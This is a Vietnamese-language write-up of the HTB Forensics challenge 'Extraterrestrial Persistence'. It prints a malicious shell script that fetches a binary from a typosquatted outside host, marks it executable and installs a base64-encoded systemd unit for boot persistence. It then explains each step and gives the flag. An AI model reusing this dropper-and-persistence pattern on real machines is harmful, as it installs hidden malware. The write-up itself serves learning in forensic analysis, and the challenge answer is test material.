---
title: "Extraterrestrial Persistence"
description: "There is a rumor that aliens have developed a persistence mechanism that is impossible to detect. After investigating her recently compromised Linux server, Pandora found a possible sample of this mechanism. Can you analyze it and find out how they install their persistence?"
pubDate: 2026-03-23
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Very Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "VeryEasy"
cover: "/images/covers/htb.jpg"
---

## 1. Scenario
* **Given:** một file tên `persistence.sh`
* **Description:** Có tin đồn rằng người ngoài hành tinh đã phát triển một cơ chế persistence không thể bị phát hiện. Sau khi điều tra Linux server vừa bị xâm nhập của mình, Pandora đã tìm thấy một mẫu nghi là cơ chế này. Hãy phân tích nó và tìm hiểu cách chúng cài đặt persistence.
* **Hints:**   
    * Không có gợi ý

## 2. Investigation
### PERSISTENCEEEEE
Nhận được file `.sh`, mình dùng `VSCode` để mở nó ra:

```sh
n=`whoami`
h=`hostname`
path='/usr/local/bin/service'
if [[ "$n" != "pandora" && "$h" != "linux_HQ" ]]; then exit; fi

curl https://files.pypi-install.com/packeges/service -o $path

chmod +x $path

echo -e "W1VuaXRdCkRlc2NyaXB0aW9uPUhUQnt0aDNzM180bDEzblNfNHIzX3MwMDAwMF9iNHMxY30KQWZ0ZXI9bmV0d29yay50YXJnZXQgbmV0d29yay1vbmxpbmUudGFyZ2V0CgpbU2VydmljZV0KVHlwZT1vbmVzaG90ClJlbWFpbkFmdGVyRXhpdD15ZXMKCkV4ZWNTdGFydD0vdXNyL2xvY2FsL2Jpbi9zZXJ2aWNlCkV4ZWNTdG9wPS91c3IvbG9jYWwvYmluL3NlcnZpY2UKCltJbnN0YWxsXQpXYW50ZWRCeT1tdWx0aS11c2VyLnRhcmdldA=="|base64 --decode > /usr/lib/systemd/system/service.service

systemctl enable service.service
```

Đầu tiên, chương trình dùng `whoami` và `hostname` để kiểm tra hai biến đó, nếu khác lần lượt `pandora` và `linux_HQ` thì chương trình sẽ tự động thoát.

Nếu đúng user, chương trình sẽ curl file `service` từ `https://files.pypi-install.com/packeges/` vào `$path` là `'/usr/local/bin/service'` rồi cấp quyền thực thi cho nó. (attacker dùng `packeges` chứ không phải `packages` để lừa mấy người bất cẩn (hi vọng không phải các bạn btw)).

Tiếp theo, chương trình sẽ echo một chuỗi base64 sau khi decode vào `/usr/lib/systemd/system/service.service`
Decode chuỗi b64 đó, mình thu được:

```
[Unit]
Description=HTB{th3s3_4l13nS_4r3_s00000_b4s1c}
After=network.target network-online.target

[Service]
Type=oneshot
RemainAfterExit=yes

ExecStart=/usr/local/bin/service
ExecStop=/usr/local/bin/service

[Install]
WantedBy=multi-user.target
```
Hai dòng `ExecStart=/usr/local/bin/service` và `ExecStop=/usr/local/bin/service` giúp file độc hại duy trì persistence trên máy nạn nhân.

Và dòng cuối cùng trong file `.sh` là `systemctl enable service.service` cấu hình để file service tự động chạy mỗi khi máy nạn nhân khởi động. (mình đọc được về cái này từ mấy ảnh dưới đây)

![](/images/posts/extraterrestrial-persistence/2026-03-23_15-33.png)

![](/images/posts/extraterrestrial-persistence/2026-03-23_15-34.png)

Btw flag là: `HTB{th3s3_4l13nS_4r3_s00000_b4s1c}`.

## 3. Solution
1. **Kết quả:** Flag là `HTB{th3s3_4l13nS_4r3_s00000_b4s1c}`
